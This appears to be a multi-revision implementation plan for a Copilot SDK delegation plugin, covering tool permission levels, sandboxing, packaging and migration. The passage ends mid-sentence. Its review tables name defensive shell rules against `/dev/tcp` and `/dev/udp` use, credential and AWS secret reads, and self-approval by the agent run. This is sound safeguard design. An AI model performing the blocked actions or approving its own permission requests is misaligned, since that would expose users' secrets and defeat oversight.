# copilot-delegate as a plugin on the Copilot SDK: implementation plan

Date: 2026-12-08 (revision 10, after review rounds 1–9 and spikes A1–A9; phase 4b, 5, 6 and 7 outcomes added 2026-12-10;
2026-12-11: phase 12 renumbered to 1.1.x and phase 13 to 1.2.0 because 1.1.0 moved the model picks into a
user-copied `models.md` template; later that day 1.2.0 renamed the skill to `delegate` and phase 13 moved to 1.3.0;
1.3.0 then took the field-feedback fixes and phase 13 moved to 1.4.0).
Inputs: `2026-12-08-sdk-engine-context.md`, `2026-12-08-rpc-engine-spike-results.md` (T1–T10, R1–R7, A1–A9),
`2026-12-08-sdk-engine-acceptance.md` (criteria, `AC-…`), `2026-12-08-sdk-engine-crosscheck.md` (X1–X5, G1–G7),
`2026-12-08-plugin-distribution.md`, `reviews/2026-12-08-plan-review-consolidated.md` (not published; B1–B4, M1–M19, m1–m9,
n1–n2, U1–U4, V1–V14 and the user decisions after them), `SKILL.md`, the designs in `docs/`,
`lib/copilot_delegate.py`, and the SDK 2.0.9 source. Anything not confirmed by the source or a spike is marked
**verify in phase N**.

Paths below are relative to `plugins/copilot/` in the new repository unless they start with `~` or `/`.

## Revision 2 (2026-12-08)

What changed:

- Tool levels are `read`, `auto`, `all`. `edit` is removed (`--tools edit` exits 3 and points at `auto`).
- `read` runs inside the OS sandbox (the local write barrier), uses the machine's own gh and AWS logins, offers no
  write tools, and decides shell calls with rules; calls the rules cannot decide go to the caller
  (`waiting_approval`).
- `auto` = `--deny-shell` / `--allow-shell` rules, then Copilot's Assisted Permissions judge, then the caller.
  No own classifier anywhere.
- `all` allows everything, outward actions and every permission kind included; only `--deny-shell` applies.
- New state `waiting_approval` and commands `approve` / `deny`; `ACTIVE` and `WAITABLE` are split.
- Releases start at 0.0.1 with no dev branch; the version and changelog check runs on the pull request.
- The review's BLOCKERs and MAJORs are fixed as mapped below. Offline checks V3 and V10 were run (section 5).

| Finding | Addressed in |
|---|---|
| B1 state guard | §2 rule 2 (code guard, three overrides); phases 0, 1, 11; AC-I2, AC-I8 |
| B2 scrub | §1 Distribution "First commit"; phase 0; §7; AC-I7 |
| B3 release gating | §1 Versions; §5 Release CI; `hooks.json` only from 1.0.0 (phase 11); AC-I3 |
| B4 read-only claim | Re-scoped by the sandbox: §1 Read level; §4 parser, known reads, git hardening, "What `read` guarantees"; §9; AC-C1, AC-C14 |
| M1 shim path | §1 Runtime process; phase 2 |
| M2 hook fail-open | §1 Policy mapping; §4 hook and handler; §7; V1 in phase 4b; AC-C3–C6 |
| M3 write/bypass fields | §4 handler (`before.path`, sandbox-bypass flags, realpath) |
| M4 outward matching | Outward denies are gone (U3). Kept for `--deny-shell` and `read`'s remote-write rules: §4 parser and rule match; AC-C2 |
| M5 engine gc in use | §1 Engine gc; phase 1; AC-I4 |
| M6 engine hash, setup failure, doctor | §1 Packaging; phase 1; AC-I5 |
| M7 login record, host, cache | §1 User config, account check, `models`; AC-I6 |
| M8 policy path | §1 Policy mapping (`--policy read-shell`); §2 rule 7; §9 |
| M9 deadline, shutdown | §3 Run lifecycle; phase 4b; AC-E3 |
| M10 creation events | §1 What replaces JSONL; §3 `session_options` |
| M11 usage samples | §1 summary table; §7; phase 5; AC-G2 |
| M12 control protocol | §1 Control channel; §3 New commands; phase 8 |
| M13 ask_user, ACTIVE/WAITABLE | §1 Caller decisions; §3; §4 hook row 1; phase 9; AC-A2, AC-B3, AC-C11 |
| M14 schema | §3 New options; phase 10; AC-B6 |
| M15 rollback both ways | §2 rules 6–7; phase 13; AC-I6, AC-I9 |
| M16 rehearsal isolation | §2 rule 6; AC-I9 |
| M17 cutover check, rollback | §2 rule 7 |
| M18 per-vendor coverage | §1 Tests; phases 3, 11 |
| M19 budget and gates | §5 budget and gates; AC-H2, AC-I10 |
| U1 handoff | No writes at `read`; the answer is the handoff (§1 Read level; X5) |
| U2 releases | 0.0.1, continuous, pull request gate (§1 Versions; §5) |
| U3 `all` | Really all (§1 All level; X7 dropped, X9) |
| U4 budget | No limit; honest estimate (§5) |

## Revision 3 (2026-12-08)

Round 2 of the review (R2-01..R2-27) and the user's round-2 decisions: `web_fetch`/`url` at `read` stay approved
as a documented caveat; the approval-timeout short-circuit is dropped; legacy `edit` records resume at `auto`.

| Item | Addressed in |
|---|---|
| R2-01 `continue_pending_work` on create | §3 lifecycle step 6, `session_options`, contract test |
| R2-02 read sandbox config | §1 Read level; §4 guarantees; phase 4b live; AC-C14 |
| R2-03 redirection targets | §4 parser, known reads, `plain_outputs` at `auto`; phase 3 |
| R2-04 path-qualified argv[0] | §4 parser; phase 3 |
| R2-05 `allow_shell` and flag allowlists | §1 Policy mapping (`read-shell.json`); §4 known reads; phase 3 V4 |
| R2-06 AWS secret and credential reads | §4 known reads (checked first); phase 3 |
| R2-07 legacy `edit` records, read-shell timeline | §1 Migration (X11); §3 New options; phases 0, 4b, 6; AC-E7, AC-I10 |
| R2-08 state guard on fresh state | §2 rule 2; AC-I8 |
| R2-09 one decision per call | §1 Caller decisions; phase 4b/9 scenario |
| R2-10 `auto` routing, AC-C6, V1 outcome | §4 hook row 8; §7; phase 4b exit; AC-C4, AC-C6 |
| R2-11 permission mode checks | §1 Migration; §3 lifecycle |
| R2-12 hook row, outside-root paths | §4 hook row 3 and handler table |
| R2-13 outward line wording | §1 Read level; X9; AC-A5 |
| R2-14 approvals from the run itself | §4 `self_control`; §7 |
| R2-15 `approve --id`, pending detail | §1 Caller decisions; §3 New commands; AC-C12 |
| R2-16 `--request-id` | §1 Control channel; §3 New commands; AC-B1 |
| R2-17 waiting-state publication | §1 Caller decisions; AC-A2 |
| R2-18 engine lock window, venv targeting | §1 Packaging; §3 lifecycle |
| R2-19 runtime manifest hash | §1 Packaging, pins |
| R2-20 0 vs `null`, high-water mark | §1 summary table; AC-D2, AC-E9, AC-G2 |
| R2-21 decodable permission kinds | §1 All level; §4 handler; AC-C16 |
| R2-22 CLI contract slips | §1 Caller decisions; §3; AC-A3, AC-B3, AC-B4, AC-D3 |
| R2-23 `xargs` / `find -exec` deny match | §4 parser |
| R2-24 live checks | phases 4b, 11; AC-C2, AC-H2, AC-I3 |
| R2-25 handler signature, async | §1 Caller decisions; §3 Components; §4 handler |
| R2-26 env list, CI, `copilot --version` | §1 account check; §3 lifecycle; §5 Release CI |
| R2-27 reverse rehearsal | §2 rule 6 |
| UD-1, UD-2 | §4 "What `read` guarantees"; §1 Caller decisions; §10 |

## Revision 4 (2026-12-08)

Round 3 of the review (R3-01..R3-21) and the round-3 user decisions: the `read` base set is widened (UD-4);
`self_control` applies at `read` and `auto` only (UD-3, decided 2026-12-09). §4 is rewritten so that every allow and
deny test is one named predicate or decision function, referenced by both the hook table and the handler table.

| Item | Addressed in |
|---|---|
| R3-01 in-root `view`/`grep`/`glob` at `read` | §4 `decide_path_read`, hook row 3, handler; phase 3; AC-C7 |
| R3-02 wrappers on the allow side | §4 parser (opaque commands since revision 6), `known_read`, `allow_hit`, git hardening; phase 3 |
| R3-03 stage 0 in the handler | §1 Auto level; §4 `decide_shell_auto` in both tables; AC-C13 |
| R3-04 newlines, bare `cd` | §4 parser; phase 3 |
| R3-05 check order, AWS verbs | §4 `remote_write`, `decide_shell_read`; phase 3 |
| R3-06 optional `tool_call_id` | §1 Caller decisions; §4 handler; phase 4b |
| R3-07 `not-run`, `unavailable` | §1 Auto level; §4 `judge_verdict`; AC-C13 |
| R3-08 mode at every level | §1 Migration (permission mode) |
| R3-09 legacy `edit`, `resume --tools` | §1 Migration; phase 9; AC-C13, AC-E7 |
| R3-10 Python 3.15 | §1 Packaging; §9; AC-F1, AC-I5 |
| R3-11 setup interpreter, runtime binary | §1 Packaging, "Which CLI" |
| R3-12 `session.options.update` in the fake | §1 Tests |
| R3-13 redirection operators | §4 parser; phase 3 |
| R3-14 pager and prompt variables | §1 account check; AC-C9 |
| R3-15 retry after the run ends | §1 Control channel; AC-A3, AC-B1, AC-B2 |
| R3-16 AC-C11 clamp case | AC-C11 |
| R3-17 live evidence | §5 rules, phase 4b; AC-C2, AC-C14 |
| R3-18 verify items as exit conditions | §5 rules and exit cells |
| R3-19 missing baseline | §1 summary table; AC-G2 |
| R3-20 plan/AC sync | §2 rule 6; V13 in phase 4b; AC-D3, AC-I3, AC-I9, AC-I10 |
| R3-21 state file, git list, gitconfig keys, brief line | §1 Caller decisions, Read level; §4 `known_read` |
| UD-4 wider base set, approval log | §4 `known_read`; phases 9, 11 |
| UD-3 `self_control` at `read`/`auto` only | §1 All level; §4 `self_control`, `decide_shell_all`, handler; §7; §10; AC-C2, AC-C16 |

## Revision 5 (2026-12-09)

Round 4 of the review (R4-01..R4-11; no user decisions). The §4 shell parser is respecified as a closed grammar
(anything not explicitly recognised is undecidable) and guarded by a differential test against bash in phase 3,
instead of patching cases one at a time.

| Item | Addressed in |
|---|---|
| R4-01 parser holes (`#`, `\|&`, leading fd, unlisted options, `>-`) | §4 parser (rewritten), `deny_hit`; phase 3 vectors and differential test; §7 |
| R4-02 `~` and relative paths in `in_roots` | §4 `in_roots(word, base)`, `decide_path_read`; phase 3 |
| R4-03 §3 mode mapping | §3 `session_options`; phase 4b |
| R4-04 optional assessment key, enum | §1 Auto level; §4 `judge_verdict`, handler; phase 9 |
| R4-05 verdict reuse by kind and target | §1 Caller decisions, `denied`; §4 handler; phase 9; AC-C11 |
| R4-06 known mutations only | §4 `remote_write`, `known_read`; phase 3; AC-C2 |
| R4-07 control receipt | §1 Control channel, Caller decisions (publication) |
| R4-08 rehearsal and the state guard | §2 rule 6 |
| R4-09 live checks | phases 4b, 5; AC-C2 |
| R4-10 `--add-dir` at `auto` | §1 Auto level; phase 9 |
| R4-11 sync and polish | §3 New options; X9; §4 parser `cd`, `sensitive`, `decide_shell_read`; phase 1; AC-A5, AC-C2, AC-C11, AC-C13 |

## Revision 6 (2026-12-09)

Round 5 of the review (R5-01..R5-18; no user decisions). §4 is restructured into two sides: a segment is
rule-approved only if every word is *plain* (anything else is undecidable), and `--deny-shell` / `self_control`
always match the normalised raw text. Wrapper unwrapping and `inner` segments are removed; wrappers are opaque.

| Item | Addressed in |
|---|---|
| R5-01 allow-side word content | §4 parser item 5 (plain words), items 4, 7; `known_read`, `allow_hit`, `in_roots`; phase 3; AC-C5 |
| R5-02 deny-side unwrapping | §4 `raw_hit`, `deny_hit`, `self_control`, `remote_write` (raw-only → caller, withdrawn in revision 7), parser item 8 (opaque); §1 Policy mapping; §7; AC-C2 |
| R5-03 login-shell env capture | §1 account check (`build_env`); phases 2, 4b; §7; AC-C9 |
| R5-04 `gh api -F k=@file`, `--input` | §4 `known_read`; phase 3 |
| R5-05 `/dev/tcp`, `/dev/udp` | §4 parser item 5; "What `read` guarantees"; phase 3 |
| R5-06 differential test | phase 3 exit; §7; AC-C5 |
| R5-07 paths in `sensitive` | §4 `sensitive`, parser item 7 (`-C`, `-chdir` bases); phase 3 |
| R5-08 `write_bash` | §4 hook row 6, handler, `decide_bash_input`; §1 Auto level; phase 9 |
| R5-09 per-status judge fields | §4 `judge_verdict`; phase 9; AC-C13 |
| R5-10 `start-`/`execute-`, `kubectl rollout` | §4 `remote_write`; phase 3 |
| R5-11 reuse definition | §1 Caller decisions; §4 handler; phase 9; AC-C11 |
| R5-12 late approval after the deadline | §1 Caller decisions; phase 9; AC-C11 |
| R5-13 close sequence | §1 Control channel; phase 8; AC-B1, AC-B2 |
| R5-14 `context_tier` | §3 `session_options`; phases 4b, 5 |
| R5-15 phase 9 coverage, orphaned verify | §1 Auto level; phase 9 |
| R5-16 unpriced models | §1 pins (`models`); phase 2; AC-A11 |
| R5-17 parser wording | §4 parser items 2, 3, 9; `known_read` (`qualified`) |
| R5-18 rehearsal in AC-I9 | AC-I9 |

## Revision 7 (2026-12-09)

Round 6 of the review (R6-01..R6-18) and the round-6 user decisions (R6-02 option C, UD-5, UD-6, UD-7). The deny
side is now a parsed match or a raw match (the round-5 raw-only `remote_write` → caller step is withdrawn, R6-08).

| Item | Addressed in |
|---|---|
| R6-01 built-in `rg` tool | §1 Policy mapping (`READ_TOOLS`); §4 hook row 3, handler, `decide_path_read` (`path`/`paths`); phases 3, 4b, 11; AC-C7 |
| R6-02 git dir outside the sandbox (option C) | §1 Read level (git grants); §3 components, lifecycle, `doctor`, summary; §4 `path_in_roots`; §7; phase 4b; AC-C14 |
| R6-03 `allow_shell` widening | §1 Policy mapping, `read-shell.json` text; §4 `known_read`; X1; phase 3 |
| R6-04 `raw_hit` forms, parsed match | §4 `raw_hit`, `deny_hit`, `self_control`; §1 Policy mapping; phase 3; AC-C2 |
| R6-05 credential-returning reads | §4 `sensitive`; §7; phase 3 |
| R6-06 input redirections, all classes | §4 `sensitive`; phase 3 |
| R6-07 native tool paths | §4 `path_in_roots`, `in_roots`, `decide_path_read`; phase 3; AC-C7 |
| R6-08 raw-only `remote_write` withdrawn | §4 `remote_write`, `decide_shell_read`; phase 3; AC-C2 |
| R6-09 `gh api` long flags | §4 `remote_write`, `known_read`; phase 3 |
| R6-10 redirection and tilde edges | §4 parser items 3, 5; phase 3 differential test |
| R6-11 PATH entries | §1 account check (`build_env`); §4 `known_read`; phases 2, 3; AC-C2 |
| R6-12 `HEAD~1`, `HEAD^`, `"foo\("` | §4 parser item 5; phase 3 |
| R6-13 kubectl in the sandbox | UD-5: §4 `known_read`, `remote_write`, `sensitive` |
| R6-14 fixture labels | phase 3 |
| R6-15 handler-coverage wording | §1 Auto level; AC-C6 |
| R6-16 `COPILOT_BASH_PATH` | §1 account check; phases 2, 3, 4b |
| R6-17 `COPILOT_*` in `--env` | §1 account check; phase 2; AC-C9 |
| R6-18 `remote_write` on decidable parses | §4 `remote_write`, decision table |
| UD-5 kubectl | §4; §10 |
| UD-6 platform scope | §1 Read level (platform), §3 components, `doctor`, `failure_reason`; §7; §8; §9; §10; AC-C14 |
| UD-7 `sandbox_read_paths` | §1 Packaging (user config), Read level; §3 summary, `doctor`; §4 `path_in_roots`, `sensitive`; §10; AC-C14 |

## Revision 8 (2026-12-09)

Round 7 of the review (R7-01..R7-20; no user decisions). Three items repair revision-7 regressions (R7-01,
R7-02, R7-05); every changed definition was re-checked against all places that state or use it.

| Item | Addressed in |
|---|---|
| R7-01 web tools back in `READ_TOOLS` | §1 Policy mapping; phase 4b; AC-C7, AC-C14 |
| R7-02 `sandbox_read_paths` validation | §1 Read level; phase 4b; AC-C14 |
| R7-03 `cd P &&` base tracking, no `CDPATH` | §4 parser item 9, `in_roots`; §1 account check; phase 3 (fixtures, `$PWD` in the differential test) |
| R7-04 flag allowlists on the parsed segment | §1 Policy mapping; §4 `known_read`, `allow_hit`; phase 3; AC-C13 |
| R7-05 lexer backslash rule | §4 parser items 1, 5; phase 3 |
| R7-06 git-grants probe | §1 Read level; phase 4b; AC-C14 |
| R7-07 runtime git env in the tool shell | phase 4b (live checks, exit verify); §7 |
| R7-08 `jq` modules and file flags | §4 `sensitive`; phase 3 |
| R7-09 terraform and `tf-readonly` positional paths | §4 `sensitive`; phase 3 |
| R7-10 redirection base | §4 `in_roots`; phase 3 |
| R7-11 `sandbox_unsupported` contract | §1 Read level (platform); §3 lifecycle; §1 Tests (fake); phase 4b; §7; AC-A2, AC-C14 |
| R7-12 question and approvals together | §1 Caller decisions; phase 9; AC-A2 |
| R7-13 phase 4b observations | phases 4b (diagnostic policy, V1 canary), 9 |
| R7-14 fixture labels, `HOME`, `"~"/x` | §4 parser item 5, `path_in_roots`; phase 3 |
| R7-15 `copilot_delegate` head, wording | §4 `self_control`; §7; AC-C2 |
| R7-16 gh aliases | §4 `remote_write`, `known_read`; phase 3 |
| R7-17 Grok in the per-vendor runs | phase 11; AC-C7 |
| R7-18 `--deny-shell` scope | §7; AC-C2 |
| R7-19 CLI-fallback `read` | §1 Migration (levels per engine) |
| R7-20 blanket statements, `<&file`, `[N]<<<` | §1 Tests (scenario pair); §4 parser item 3, hook-table note |

## Revision 9 (2026-12-09)

Round 8 of the review (R8-01..R8-15; no user decisions). R8-01 replaces the revision-8 `cd P &&` rule with a
smaller tracked-prefix rule; every place that stated the old rule was updated and re-checked.

| Item | Addressed in |
|---|---|
| R8-01 tracked `cd` prefix (replaces R7-03's rule) | §4 parser item 9, `in_roots`, `sensitive` (`cd` targets); §1 account check; phase 3 (fixtures; real `cd`, `pwd -P`, symlinked corpus directory in the differential test); §8; AC-C5 |
| R8-02 `jq -f`/`--from-file` | §4 `sensitive`; phase 3 |
| R8-03 symlink-following search flags | §4 `known_read` base set; phase 3 |
| R8-04 diagnostic without the header | §1 upgrade procedure; phase 4b; §7 |
| R8-05 host-support semantics | §1 Read level (platform), upgrade procedure; phase 4b; AC-C14 |
| R8-06 tilde expanded once | §4 `path_in_roots`, `decide_path_read`; phase 3 |
| R8-07 phase-3 fixtures | phase 3 (`cd sub && cat ../../x`, opposite-side R7-10 fixtures) |
| R8-08 `raw_hit` comment boundary | §4 `raw_hit`; phase 3; AC-C2 |
| R8-09 non-directory `sandbox_read_paths` | §1 Read level; phase 4b; AC-C14 |
| R8-10 AC-C14 phase split | AC-C14 |
| R8-11 fallback `all` outward deny | §1 Migration (levels per engine) |
| R8-12 `[N]>&W` with a non-fd `W` | §4 parser item 3; phase 3 |
| R8-13 dashed git builtins | §7 |
| R8-14 `CDPATH`, `BASH_ENV`, `ENV` in `--env` | §1 account check; phase 2; AC-C9 |
| R8-15 wording | §6 X1; §8 |

## Revision 10 (2026-12-09)

Round 9 of the review (R9-01..R9-07; no user decisions). Each fix removes a fast path; stale text was replaced,
not kept beside the new text.

| Item | Addressed in |
|---|---|
| R9-01 `cd` outside the tracked prefix → whole command to the caller | §4 parser item 9, `in_roots`, `sensitive`, `known_read` (base set), `decide_shell_read`, `decide_shell_auto`; phase 3; AC-C5 |
| R9-02 relative qualified argv[0] | §4 `known_read`, `allow_hit`; phase 3; AC-C5 |
| R9-03 `diff` with directory operands | §4 `known_read` (base set); phase 3; AC-C5 |
| R9-04 broken-prefix check, input and output redirections | §4 `in_roots`, `decide_shell_read`; phase 3; AC-C5 |
| R9-05 no `env` in the R5-03 probe | phase 4b (fixed diagnostic script, whole-run dummy-secret assertion); AC-C9 |
| R9-06 one host-support clause | phase 4b |
| R9-07 discriminating `git -C` stdin fixture | phase 3 |

## 1. Decisions

### Distribution (user decisions, final)

- **Repository:** public `november-skills` on the user's personal GitHub account, a marketplace monorepo:
  `.claude-plugin/marketplace.json` at the root, one plugin per tool, `plugins/copilot/` first. License AGPL-3.0,
  with `LICENSE` at the root and a copy in `plugins/copilot/` (the installed copy holds only the plugin directory;
  m9). The README says the SDK and runtime are downloaded at setup, not redistributed.
- **First commit (B2):** fresh history, built from an allowlisted staging tree that the user reviews file by file.
  `tests/fixtures/state-v1/` and `tests/fixtures/sdk/` are generated against the fake runtime from the old code,
  never copied from real runs. CI runs a generic-pattern test (`tests/test_no_personal_data.py`: absolute home
  paths, e-mail addresses, token shapes) plus salted hashes of known personal strings. A local denylist scan, kept
  outside the repository, runs before the first push and before every push of copied docs. Commits use the user's
  own e-mail as author (user decision 2026-12-09; commit metadata is not scanned by the personal-data test).
- **Versions (U2, B3):** semver per plugin, starting at **0.0.1**. No dev branch; every merged pull request that
  touches `plugins/copilot/**` is a release. `version` lives only in `plugins/copilot/.claude-plugin/plugin.json`;
  `CHANGELOG.md` has a heading per version. The pull request check fails unless such a diff bumps the version and
  adds the matching changelog heading; CI creates the tag `copilot-vX.Y.Z` after merge. Users opt into
  auto-update with `extraKnownMarketplaces.<mkt>.autoUpdate: true`.
- **Multi-user:** nothing personal is hard-coded in code, policies, tests or docs; the account check is strict.

### Packaging

| Topic | Decision | Reason |
|---|---|---|
| Launcher | `bin/copilot-delegate` (sh) looks for `python3.15` … `python3.11`, then `python3`, takes the first in the tested range (3.11–3.15), and runs `lib/copilot_delegate.py`, located through `$0`. None in range → `{"error": "Python 3.11–3.15 is required …", "kind": "setup"}`, exit 1 (R3-10). | `bin/` is on PATH while the plugin is enabled; the plugin directory changes on every update. |
| Import boundary | `lib/copilot_delegate.py` is stdlib-only and runs on the system Python. Only `lib/sdk_engine.py` imports `copilot`. `start_run` spawns `_supervise` directly with the engine's venv Python; `models` runs in the venv Python as a subprocess; `doctor` stays on the system Python and probes the venv in a subprocess only when the engine is complete (n2, M6). | Short commands need no venv; a broken engine stays diagnosable. |
| Engine location | `~/.cache/copilot-delegate/engine/<hash>/` holding `venv/`, `runtime/`, `engine.json`, `setup.log`, `in-use.lock`, `last-used`. `<hash>` = first 16 hex digits of SHA-256 over `requirements.lock`, `lib/engine_pin.json`, the chosen Python's `major.minor`, the platform tag and the interpreter's realpath (M6). Override: `COPILOT_DELEGATE_ENGINE_DIR`. | Same path for every command and install mode; a changed pin or Python gets a new directory. |
| Setup | `lib/engine_setup.py` (stdlib), launched as `<chosen> -I` (also the detached installer, which gets the resolved engine root in `COPILOT_DELEGATE_ENGINE_DIR`). Every step runs with the engine dir as cwd, without the caller's `PYTHONPATH`, venv, pip-target and token variables; local find-links entries (`PIP_FIND_LINKS`, `UV_FIND_LINKS`) become `file://` URIs resolved against the caller's cwd, before the detached installer is spawned too. `uv venv --python <chosen>` + `uv pip install --python <venv>/bin/python --require-hashes --only-binary :all: -r requirements.lock` when `uv` is on PATH, else `<chosen> -I -m venv` + `<venv>/bin/python -I -m pip install --require-hashes --only-binary :all:`; the install-time probe holds the install lock; then `<venv>/bin/python -I -m copilot download-runtime` into `runtime/` (`COPILOT_CLI_EXTRACT_DIR`), and a manifest hash over `prebuilds/<platform>/` (sorted relative path + SHA-256 of every file) is compared with `engine_pin.json` (m8, R2-19; the SDK keeps no archive to hash). `engine.json` (with the runtime path `runtime/prebuilds/<platform>/copilot-runtime` and the manifest hash; R3-11) is written last, atomically. One installer at a time (`flock` on `engine/<hash>.lock`). On failure: `setup-failed.json` `{at, attempts, log_tail}`; retries back off (1 min, 10 min, 1 h). `requirements.lock` is universal (CPython 3.11–3.15, including cp315 wheels, and both macOS arches) with hashes. | Hash checking is enforced (V10). An interrupted install is never "complete"; a failed one stops retrying in a loop. |
| When setup runs | (1) From 1.0.0 (phase 11) a `SessionStart` hook (`hooks/hooks.json` → `${CLAUDE_PLUGIN_ROOT}/bin/copilot-delegate-setup`): if `engine.json` exists it exits at once; otherwise it spawns the installer with stdin/stdout/stderr on `DEVNULL`, `start_new_session=True`, `close_fds=True` (log to `setup.log`) and returns. It prints nothing and never fails the session (m5). (2) Lazily, in every version: an SDK-engine `run`, `resume` or `models` without a complete engine starts the installer (unless one is running or backing off) and returns `{"error": "engine setup in progress; retry shortly" \| "engine setup failed; see log", "kind": "setup", "log": …}`, exit 1. | Before 1.0.0 the SDK engine is opt-in (`--engine sdk`), so nobody downloads anything at session start (B3). |
| Engine gc | The launcher takes a shared `flock` on `in-use.lock` and touches `last-used` when it selects the engine; `start_run` hands the fd to the supervisor like the lease, and `models`, the `doctor` probe and setup hold it until they exit (R2-18). `gc` removes `engine/<hash>/` only when the hash is not current, it gets the lock exclusively without blocking, and `last-used` is older than 14 days (M5). | Covers the selection-to-`run.json` window, `models`/`doctor`, and two plugin copies (dev checkout + installed). |
| User config | `~/.config/copilot-delegate/config.json` (`COPILOT_DELEGATE_CONFIG` overrides), dir mode 0700, file 0600, written atomically: `{"account": {"host", "login"}, "sandbox_read_paths": […]}`. Recorded lazily by the first SDK `run`, `models` or `doctor` that finds it absent, from `lastLoggedInUser` (`{host, login}`) in `~/.copilot/config.json`; never overwritten; `doctor --set-account LOGIN [--host H]` changes it; `doctor` prints where it came from (M7). `sandbox_read_paths` (UD-7): extra read-only paths for the `read` sandbox, default `["~/.config/gh", "~/.aws"]`; see §1 Read level. | A user who logs in after setup is not stuck. |

### SDK / CLI pinning and the upgrade check

- **Pins (AC-F1):** `requirements.lock` (exact versions and hashes: `microsoft-copilot-sdk==2.0.9` and its
  dependencies) and `lib/engine_pin.json` `{"sdk": "2.0.9", "cli": "1.0.122", "protocol": 4,
  "runtime_manifest_sha256": {<platform>: …}}`.
- **Which CLI:** the SDK's pinned runtime, downloaded at setup into the engine directory
  (`COPILOT_CLI_EXTRACT_DIR`, confirmed in the SDK source). The shim execs `prebuilds/<platform>/copilot-runtime`
  (`download-runtime` does not create the `copilot` alias; R3-11); the engine passes that path from `engine.json`;
  a run never downloads. Phase 1 checks the download with no SDK outside the venv. Tests replace it with
  `COPILOT_DELEGATE_RUNTIME`. The user's installed `copilot` is never run; it is only the source of the login.
- **Start-up gate (every SDK run, `models`, `doctor` probe):** `copilot.__version__` and `client.get_status()`
  (`version`, `protocol_version`) must equal the pin, else `failed` / `engine_mismatch` before any session exists.
- **`models`:** `client.list_models()` on the pinned runtime with a dedicated home (`<state>/models-home`, made by
  `prepare_home`; `doctor` uses the same; G2). Output `{models: [{id, name, multiplier, category}], cached_at,
  source: "sdk", cached}`, `multiplier` a number (X3), `category` the model's `modelPickerPriceCategory` (the CLI
  engine's `copilotPriceCategory`). `Model.billing` and its `multiplier` are optional in the SDK: a
  model without them is listed with `multiplier` omitted and `"unpriced": true` (never as `0`, which is a real
  price) (R5-16). The cache is keyed by account and engine hash, and is served only
  after the account gate passes (M7).
- **Upgrade procedure:** `docs/upgrade-checklist.md` (phase 11, AC-F4, G5): update the pin files → setup → offline
  suite (incl. `tests/test_sdk_contract.py`) → `tests/live/smoke.py --all` → **re-run spike A1** (the judge on
  named commands) and the auto-approval coverage check, because `auto` depends on an experimental API tied to the
  CLI; also re-check the decodable permission kinds and judge statuses (an unknown one raises in the SDK before
  the handler runs; R2-21, R3-07), run the phase-4b git diagnostic script (R8-04) and record the
  `get_host_support()` answer (R8-05) → changelog → release. No automatic check for new SDK versions.

### Migration and compatibility

- **Engine flag, then switch, then delete.** `run`/`resume`/`models`/`doctor` take `--engine cli|sdk` (also
  `COPILOT_DELEGATE_ENGINE`); the default is `cli` until phase 11, and phase 13 deletes the CLI engine after the
  soak. `run.json` records `engine` (absent = `cli`) and `engine_dir`.
- **Levels per engine:** the SDK engine accepts `read`, `auto`, `all`. Until 1.0.0 the CLI engine keeps today's
  three levels. From 1.0.0 `--tools edit` exits 3 on both engines ("`--tools edit` was removed; use `--tools
  auto`"), and the CLI engine (emergency fallback only, with a warning) accepts `read` (without `allow_shell`) and
  `all` with their old semantics (fallback `all` keeps the old outward deny, `OUTWARD_DENY` and the prompt's
  prohibition, so it is narrower than SDK `all`; the fallback warning says so; R8-11); `auto` and `read` +
  `allow_shell` need the SDK engine (exit 3, "read-shell needs the SDK engine"). The CLI-fallback `read` offers no
  shell and no write tool, so UD-6's "never unsandboxed" (which concerns runs that offer a shell) does not apply to
  it (R7-19).
- **Legacy `edit` records (R2-07, X11):** a record with `tools: edit` (every pre-1.0.0 `edit` run, including every
  old `--policy read-shell` run, whose installed policy is `tools: edit`) resumes at `auto`, with its `allow_shell`
  as stage-0 approvals and a warning. **An old read-shell review therefore resumes with write capability.**
  `resume --tools read` picks the stricter level (shell offered with the record's `allow_shell`). Phase 9
  implements the mapping; in phases 5–8 an SDK resume of a legacy `edit` record exits 3 ("needs 0.10.0") (R3-09).
- **`resume --tools` (R3-09):** accepts any level not wider than the record's (`all` → `auto` or `read`; `auto` or
  legacy `edit` → `read`); widening exits 3. `run --session` turns take the turn's own options, as today (only
  cwd, isolate and sandbox are pinned), so they need no mapping.
- **`format_version`** in `run.json` and `session.json` (absent = 1; this work writes 2; version 2 only adds
  fields). Code reads every version up to its own and refuses to modify a newer one. From phase 0, code also
  refuses to settle or modify a record whose `engine` it does not know (m2). `tests/fixtures/state-v1/` holds
  records generated by the current code against the fake (B2); `tests/test_format_compat.py` settles, resumes,
  reads and gc's them.
- **Old runs:** same run-directory layout; `summary.json`, `stdout.raw(.xz)` and gc records are read unchanged.
  After phase 13 the offline JSONL decoder stays so `settle` can still summarise a leftover CLI-engine run from
  `stdout.raw` (M15); runs that cannot be summarised get `supervisor_lost`.
- **Old sessions and resume:** `resume RUN_ID` and `run --session NAME` use the current default engine whatever
  engine created the conversation (`client.resume_session`, T9). Every instruction, permission, hook, tool and
  schema option is passed again on resume, from one function (`session_options(meta)`).
- **Permission mode (R2-11, R3-08):** the mode is set at every level: `manual` at `read` and `all`, `assisted` at
  `auto`. On create it is passed in `permissions.mode` and `session.permission_mode_result` is checked. On resume it
  is not passed; the engine calls `session.rpc.permissions.clear_resume_escalation()`, then `set_mode` with the same
  mapping, and checks both results and the authoritative mode, so a resumed history cannot restore `allow-all` or
  `assisted`. At `read` anything but `manual` → `failed` / `engine_mismatch`; `allow-all` at `auto` →
  `engine_mismatch`; `auto` without `assisted` → a warning (every call then goes to the caller). **Verify in phase
  5.**
- **gc:** unchanged rules for runs and sessions; `compress_stream` handles `events.jsonl` like `stdout.raw`;
  `RUN_DROPPED` gains `control`, `progress.json`, `waiting.json`, `events.jsonl.xz.tmp` (and `runtime-env.json`);
  plus the engine rule above. The shared home of `models` and `doctor` (`<state>/models-home`) loses its runtime
  logs (`logs/*`) and conversations (`session-state/*`), and `<state>/sdk-calls` the call directories a killed call
  left, once past `--older-than` and never younger than an hour (`SHARED_MIN_AGE`, longer than any call); the home's
  config and the runtime's dot-named lock files stay (phase 6).

### Supervisor, control channel, between turns

- **Supervisor:** one detached process per run, started by `start_run` with the same lease / `ready` /
  `supervisor.json` / watchdog protocol, with the engine's venv Python. `_supervise` keeps its synchronous
  preamble and then calls `asyncio.run(sdk_engine.supervise(...))`; `finalize_once` runs in `finally`.
- **Runtime process (M1):** `RuntimeConnection.for_spawned_stdio(path=<venv python>, args=["-I", <absolute path of
  lib/runtime_shim.py from __file__>, pid_file, stderr_log, env_file, cli_path], env=build_runtime_env(...),
  working_directory=copilot_cwd, base_directory=home)`. The shim calls `os.setsid()`, writes its pid, points fd 2 at
